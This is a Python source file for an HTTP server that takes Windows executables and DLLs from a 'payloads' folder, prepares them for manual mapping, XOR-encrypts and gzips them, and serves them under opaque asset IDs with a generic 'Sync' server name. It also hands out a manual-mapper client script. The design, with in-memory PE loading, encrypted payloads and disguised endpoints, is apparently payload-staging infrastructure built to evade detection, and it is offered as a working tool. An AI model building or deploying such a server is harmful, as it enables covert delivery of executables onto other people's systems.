"""
Server mapper — opaque asset IDs, gzip, optional auth + payload key.

Usage (local):
    python mapper_server.py --dir ./payloads --manifest manifest.json

Client:
    python mapper_client.py https://host/api/v1/sync?asset=main --key TOKEN

Deploy on VPS — see deploy/mapper.service + deploy/nginx.conf
"""

from __future__ import annotations

import argparse
import gzip
import hashlib
import json
import os
import sys
import secrets
from http.server import BaseHTTPRequestHandler, HTTPServer
from typing import Optional
from urllib.parse import parse_qs, urlparse

from pe_core import MapError, pack_package, prepare_pe, validate_pe

PE_DIR = "."
MANIFEST: dict[str, str] = {}
API_KEY = ""
PAYLOAD_KEY = ""


def _xor_crypt(data: bytes, key: str) -> bytes:
    if not key:
        return data
    kb = hashlib.sha256(key.encode()).digest()
    out = bytearray(len(data))
    for i, b in enumerate(data):
        out[i] = b ^ kb[i % len(kb)]
    return bytes(out)


def _load_manifest(path: str) -> dict[str, str]:
    if not os.path.isfile(path):
        return {}
    with open(path, encoding="utf-8") as fh:
        raw = json.load(fh)
    assets = raw.get("assets", raw)
    out: dict[str, str] = {}
    for asset_id, spec in assets.items():
        if isinstance(spec, str):
            out[asset_id] = spec
        elif isinstance(spec, dict) and "file" in spec:
            out[asset_id] = spec["file"]
    return out


def _build_manifest_from_dir(directory: str) -> dict[str, str]:
    out: dict[str, str] = {}
    for name in os.listdir(directory):
        if name.lower().endswith((".exe", ".dll")):
            aid = hashlib.sha256(name.encode()).hexdigest()[:12]
            out[aid] = name
    return out


class Handler(BaseHTTPRequestHandler):
    server_version = "Sync/1.0"

    def log_message(self, fmt: str, *args) -> None:
        print(f"[{self.address_string()}] {fmt % args}")

    def _auth_ok(self) -> bool:
        if not API_KEY:
            return True
        auth = self.headers.get("Authorization", "")
        if auth == f"Bearer {API_KEY}":
            return True
        if self.headers.get("X-Api-Key") == API_KEY:
            return True
        return False

    def _send(self, code: int, body: bytes, content_type: str = "application/octet-stream") -> None:
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self) -> None:
        parsed = urlparse(self.path)
        path = parsed.path.rstrip("/") or "/"

        if path in ("/", "/health", "/api/health"):
            self._send(200, b'{"ok":true}', "application/json")
            return

        if path.startswith("/api/v1/client/"):
            if not self._auth_ok():
                self._send(401, b"")
                return
            name = path.split("/api/v1/client/", 1)[1]
            allowed = {"manual_mapper.py", "mapper_client.py"}
            if name not in allowed or ".." in name or "/" in name:
                self._send(404, b"")
                return
            mod_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), name)
            if not os.path.isfile(mod_path):
                self._send(404, b"")
                return
            with open(mod_path, "rb") as fh:
                self._send(200, fh.read(), "text/plain; charset=utf-8")
            return

        if not self._auth_ok():
            self._send(401, b"")
            return

        if path != "/api/v1/sync":
            self._send(404, b"")
            return

        qs = parse_qs(parsed.query)
        asset = (qs.get("asset") or qs.get("id") or [""])[0]
        if not asset or asset not in MANIFEST:
            self._send(404, b"")
            return

        pe_name = MANIFEST[asset]
        pe_path = os.path.join(PE_DIR, pe_name)
        if not os.path.isfile(pe_path):
            self._send(404, b"")
            return

        try:
            with open(pe_path, "rb") as fh:
                raw = fh.read()
            validate_pe(raw)
            blob = pack_package(prepare_pe(raw))
            blob = _xor_crypt(blob, PAYLOAD_KEY)
            body = gzip.compress(blob, compresslevel=9)
        except MapError as exc:
            print(f"[sync] {asset}/{pe_name}: {exc}", flush=True)
            self._send(400, b"")
            return
        except Exception as exc:
            print(f"[sync] {asset}/{pe_name}: FATAL {type(exc).__name__}: {exc}", flush=True)
            self._send(500, b"")
            return

        enc = self.headers.get("Accept-Encoding", "")
        if "gzip" not in enc.lower():
            body = gzip.decompress(body)
        self._send(200, body)

    def do_HEAD(self) -> None:
        self.do_GET()


def write_sample_manifest(directory: str, path: str) -> None:
    manifest = {"assets": {aid: {"file": fn} for aid, fn in _build_manifest_from_dir(directory).items()}}
    with open(path, "w", encoding="utf-8") as fh:
        json.dump(manifest, fh, indent=2)
    print(f"Wrote {path}")


def main() -> int:
    global PE_DIR, MANIFEST, API_KEY, PAYLOAD_KEY

    p = argparse.ArgumentParser(description="Server-side PE mapper")
    p.add_argument("--dir", default="./payloads", help="Directory with PE files")
    p.add_argument("--manifest", default="manifest.json")
    p.add_argument("--host", default="0.0.0.0")
    p.add_argument("--port", type=int, default=8765)
    p.add_argument("--api-key", default=os.environ.get("MAPPER_API_KEY", ""))
    p.add_argument("--payload-key", default=os.environ.get("MAPPER_PAYLOAD_KEY", ""))
    p.add_argument("--init-manifest", action="store_true", help="Generate manifest.json from --dir")
    args = p.parse_args()

    PE_DIR = os.path.abspath(args.dir)
    manifest_path = os.path.abspath(args.manifest)
    os.makedirs(PE_DIR, exist_ok=True)

    if args.init_manifest:
        write_sample_manifest(PE_DIR, manifest_path)
        return 0

    MANIFEST = _load_manifest(manifest_path)
    if not MANIFEST:
        MANIFEST = _build_manifest_from_dir(PE_DIR)
    if not MANIFEST:
        print(f"ERROR: no assets in {PE_DIR}", file=sys.stderr)
        print(f"ERROR: manifest {manifest_path} missing or empty", file=sys.stderr)
        print("Fix: copy .exe to payloads/ and run:", file=sys.stderr)
        print(f"  python3 mapper_server.py --init-manifest --dir {PE_DIR} --manifest {manifest_path}", file=sys.stderr)
        return 1

    for asset_id, fname in MANIFEST.items():
        fpath = os.path.join(PE_DIR, fname)
        if not os.path.isfile(fpath):
            print(f"ERROR: asset '{asset_id}' -> missing file {fpath}", file=sys.stderr)
            return 1

    API_KEY = args.api_key or os.environ.get("MAPPER_API_KEY", "")
    PAYLOAD_KEY = args.payload_key or os.environ.get("MAPPER_PAYLOAD_KEY", "")

    try:
        httpd = HTTPServer((args.host, args.port), Handler)
    except OSError as exc:
        print(f"ERROR: bind {args.host}:{args.port} -> {exc}", file=sys.stderr)
        return 1

    print(f"listening http://{args.host}:{args.port}", flush=True)
    print(f"assets: {', '.join(MANIFEST)}", flush=True)
    print("endpoint: GET /api/v1/sync?asset=<id>", flush=True)
    if API_KEY:
        print("auth: Bearer token required", flush=True)
    httpd.serve_forever()
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except Exception as exc:
        print(f"FATAL: {exc}", file=sys.stderr)
        raise SystemExit(1)
